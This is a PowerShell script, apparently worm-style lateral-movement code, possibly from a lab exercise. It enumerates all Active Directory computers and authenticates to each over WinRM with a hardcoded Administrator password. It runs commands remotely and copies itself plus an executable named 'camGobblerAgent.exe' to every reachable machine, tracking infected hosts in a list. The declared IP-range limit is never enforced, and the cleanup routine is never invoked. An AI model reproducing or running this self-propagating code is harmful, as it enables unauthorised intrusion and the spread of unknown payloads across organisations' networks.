function fileTransfer($hostInfoMapping, $adminCredential, $selfPath, $name) {
    foreach ($machine in $hostInfoMapping.Keys) {
        if ($hostInfoMapping[$machine]["WinRM"]) {
            $session = $null
            try {
                $session = New-PSSession -ComputerName $machine -Credential $adminCredential -ErrorAction Stop
                $destination = Invoke-Command -Session $session -ErrorAction Stop -ScriptBlock {
                    $localFolder = "C:\rep_dir_$env:COMPUTERNAME"
                    if (-not (Test-Path -LiteralPath $localFolder -ErrorAction Stop)) {
                        New-Item -Path $localFolder -ItemType Directory -Force -ErrorAction Stop | Out-Null
                    }
                    Join-Path -Path $localFolder -ChildPath $using:name
                }
                Copy-Item -LiteralPath $selfPath -Destination $destination -ToSession $session -Force -ErrorAction Stop
                Write-Host "Copied self to $machine at '$destination'."
            } catch {
                Write-Error "Failed to copy to ${machine}: $_" -ErrorAction Continue
            } finally {
                if ($session) {
                    Remove-PSSession -Session $session
                }
            }
        }
    }
}

function Remove-LocalAndRemoteCopies($sharePath, $hostInfoMapping, $adminCredential) {
    #clean up local copies
    if (Test-Path $sharePath) {
        Remove-Item -Path $sharePath -Recurse -Force
        Write-Host "Removed local directory at '$sharePath'."
    }
    foreach ($machine in $hostInfoMapping.Keys) {
        if ($hostInfoMapping[$machine]["WinRM"]) {
            Invoke-Command -ComputerName $machine -Credential $adminCredential -ScriptBlock {        
                $remoteFolder = "C:\rep_dir_$env:COMPUTERNAME"
                param($remoteFolder)
                if (Test-Path $remoteFolder) {
                    Remove-Item -Path $remoteFolder -Recurse -Force
                    Write-Host "Removed remote directory at '$remoteFolder'."
                }
            } -ArgumentList $remoteFolder -ErrorAction SilentlyContinue
        }
    }
}


# check if handled host list exists and is not empty
$selfPath = [System.Diagnostics.Process]::GetCurrentProcess().MainModule.FileName
$name = [System.IO.Path]::GetFileName($selfPath)
$shareName = "rep_dir_$env:COMPUTERNAME"
$sharePath = "C:\$shareName"
$hasMutex = $false
$mutex = $null
$camExeName = "camGobblerAgent.exe"
$camPath = Join-Path -Path (split-path $selfPath -Parent) -ChildPath $camExeName

try {
    #MUTEX
    $mutexName = "Global\rep_dir_$env:COMPUTERNAME"
    $mutex = New-Object System.Threading.Mutex($false, $mutexName)
    try {
        $hasMutex = $mutex.WaitOne(0)
    } catch [System.Threading.AbandonedMutexException] {
        $hasMutex = $true
    }

    if (-not $hasMutex) {
        Write-Host "Another instance is already running. Exiting."
        exit
    }

    if (-not (Test-Path $sharePath)) {
        New-Item -Path $sharePath -ItemType Directory -Force
    }

    $handledHostListPath = "$sharePath\handledHosts.txt"
    $handledHostsListExists = $false
    $isHandledHostListEmpty = $false
    $handledHostsList = @()

    $adminUName = "Administrator"
    $adminPassword = "Superhemmelig123!"

    $adminCredential = New-Object System.Management.Automation.PSCredential ($adminUName, (ConvertTo-SecureString $adminPassword -AsPlainText -Force))

    $allowedRanges = @( 
        "192.168.70.0/24", 
        "192.168.71.0/24", 
        "192.168.72.0/24", 
        "192.168.73.0/24", 
        "192.168.74.0/24"
    )

    $selfMachine = $env:COMPUTERNAME
    Write-Host "Self machine: $selfMachine"

    if (Test-Path -Path $handledHostListPath -PathType Leaf) {
        $handledHosts = Get-Content -Path $handledHostListPath
        if ($handledHosts.Count -eq 0) {
            Write-Host "Handled host list is empty."
            $isHandledHostListEmpty = $true
        } else {
            $handledHostsListExists = $true
        }
    } else {
        Write-Host "Handled host list does not exist."
    }

    if ($handledHostsListExists -and -not $isHandledHostListEmpty) {
        $handledHosts = Get-Content -Path $handledHostListPath

        Write-Host "Handled host list exists and is not empty."
        Write-Host "Handled hosts:"
        Write-Host "Will ignore these hosts in future operations."

        foreach ($hostEntry in $handledHosts) {
            $h, $ip = $hostEntry -split ',', 2
            if ($h -eq $selfMachine) {
                Write-Host "Skipping self machine: $selfMachine"
                continue
            }
            if ($ip -eq $env:COMPUTERNAME) {
                Write-Host "Skipping self machine IP: $ip"
                continue
            }
            
            $handledHostsList += $h

            Write-Host "`tHost: $h, IP: $ip"
        }
    }

    
    Write-Host "Handled host list does not exist or is empty."
    Write-host "I am the original typeshifter." -ForegroundColor Red

    $machinesInAD = ([adsisearcher]"objectClass=computer").Findall() | ForEach-Object { $_.Properties.name }
    Write-Host "Machines discovered in AD:"
    $machinesInAD | ForEach-Object { Write-Host "`t$_" }

    $hostInfoMapping = @{}
    foreach ($machine in $machinesInAD) {
        if ($machine -eq $selfMachine) {
            Write-Host "Skipping self machine: $selfMachine"
            continue
        }

        if ($machine -in $handledHostsList) {
            Write-Host "Skipping already handled host: $machine"
            continue
        }
        $hostInfoMapping[$machine] = @{}
        $hostInfoMapping[$machine]["IPv4"] = (Resolve-DnsName -Name $machine -ErrorAction SilentlyContinue).IPAddress
        $hostInfoMapping[$machine]["WinRM"] = $false

        try {
            $testSession = New-PSSession -ComputerName $machine -Credential $adminCredential -ErrorAction Stop
            if ($testSession) {
                $hostInfoMapping[$machine]["WinRM"] = $true
                Remove-PSSession -Session $testSession
            }
        } catch {
            Write-Host "WinRM not available on $machine."
        }
    }

    if ($hostInfoMapping.Count -eq 0) {
        Write-Host "No hosts to process."
        return
    }

    Write-Host "Host to IP mapping:"
    $hostInfoMapping.GetEnumerator() | ForEach-Object { 
        $key = $_.Key
        $value = $_.Value
        $ip = $value["IPv4"] -join ', '
        $winrm = $value["WinRM"]
        Write-Host "`t$key -> IP: $ip, WinRM: $winrm"
    }

    # test WinRM connectivity to each host
    foreach ($machine in $hostInfoMapping.Keys) {
        
        $ip = $hostInfoMapping[$machine]["IPv4"] -join ', '
        Write-Host "Testing WinRM connectivity to $machine ($ip)..."
        $result = Test-WSMan -ComputerName $machine -ErrorAction SilentlyContinue
        if ($result) {
            Write-Host "WinRM is reachable on $machine ($ip)."
        } else {
            Write-Host "WinRM is NOT reachable on $machine ($ip)."
        }
        $hostInfoMapping[$machine]["WinRM"] = $result
    }

    #check command on all hosts reachable via WinRM
    foreach ($machine in $hostInfoMapping.Keys) {
        Write-Host "--------------------------------------------------"
        if ($hostInfoMapping[$machine]["WinRM"]) {
            Add-Content -LiteralPath $handledHostListPath -Value "$machine, $($hostInfoMapping[$machine]['IPv4'] -join ', ')"
            Write-Host "Running command on $machine..."
            # Example command, replace with actual command as needed
            $commandResult = Invoke-Command -ComputerName $machine -Credential $adminCredential -ScriptBlock { hostname; whoami } -ErrorAction SilentlyContinue
            Write-Host "Command result for $machine ->  $commandResult"
        } else {
            Write-Host "Skipping $machine as it is not reachable via WinRM."
        }
        Write-Host "--------------------------------------------------"
    }

    

    # copy file to all reachable hosts via WinRM

    fileTransfer $hostInfoMapping $adminCredential $selfPath $name
    fileTransfer $hostInfoMapping $adminCredential $handledHostListPath "handledHostList.txt" 
    fileTransfer $hostInfoMapping $adminCredential $camPath $camExeName
    write-host "File transfer completed." -ForegroundColor Green

    sleep -seconds 60
    
} finally {
    if ($hasMutex) { $mutex.ReleaseMutex() }
    if ($mutex) { $mutex.Dispose() }
    Write-Host "Script execution completed." -ForegroundColor Cyan
}

